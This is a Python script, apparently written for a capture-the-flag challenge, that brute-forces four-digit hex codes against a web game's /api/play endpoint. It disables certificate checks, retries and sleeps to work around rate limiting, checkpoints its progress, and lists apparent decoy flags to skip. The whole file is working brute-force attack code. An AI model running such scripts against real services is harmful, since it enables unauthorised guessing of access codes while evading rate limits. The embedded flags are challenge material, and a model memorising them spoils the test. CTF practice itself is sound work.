import requests, urllib3, time, sys, os
urllib3.disable_warnings()
BASE="https://dead-air-1380c88a7cf6.136-85-90-197.sslip.io"
DEC={"AICA{f4c70ry_d3f4ul75_0p3n_0nly_7h3_b4773ry_c0v3r}","AICA{bl00p3r_r33l_574rr1ng_y0u_4nd_4_d3bu6_h34d3r}","AICA{7h15_15_0nly_4_7357_c4rd_pl3453_574nd_by}"}
KNOWN={"NO SIGNAL","FACTORY RESET","BLOOPER REEL","TRACKING ERROR","EJECT: tape unreadable"}
s=requests.Session(); s.verify=False
def play(code):
    for _ in range(6):
        try: r=s.post(BASE+"/api/play",json={"code":code},timeout=8)
        except Exception: time.sleep(0.1); continue
        if r.status_code==429: time.sleep(0.22); continue
        try: return r.json()
        except Exception: return {}
    return {}
try: start=int(open("hex_idx.txt").read(),16)
except Exception: start=0
print("hex brute start",hex(start),flush=True)
i=start; t0=time.time(); n=0
while i<=0xFFFF:
    hx=f"{i:04X}"
    i+=1
    if hx.isdigit():   # all decimal digits -> already covered by decimal brute
        continue
    code=f"CH3-{hx}-RESET"
    j=play(code); n+=1
    scr=j.get("screen"); tape=j.get("tape")
    if (tape and tape not in DEC) or (scr not in (None,)+tuple(KNOWN)):
        print("[+] HIT",code,j,flush=True); open("hex_hit.txt","w").write(code+"\n"+str(j)); sys.exit(0)
    if n%500==0:
        open("hex_idx.txt","w").write(f"{i:04X}")
        print(f"  hex progress 0x{i:04X} n={n} {n/(time.time()-t0):.1f}/s",flush=True)
    time.sleep(0.07)
print("hex done",flush=True)
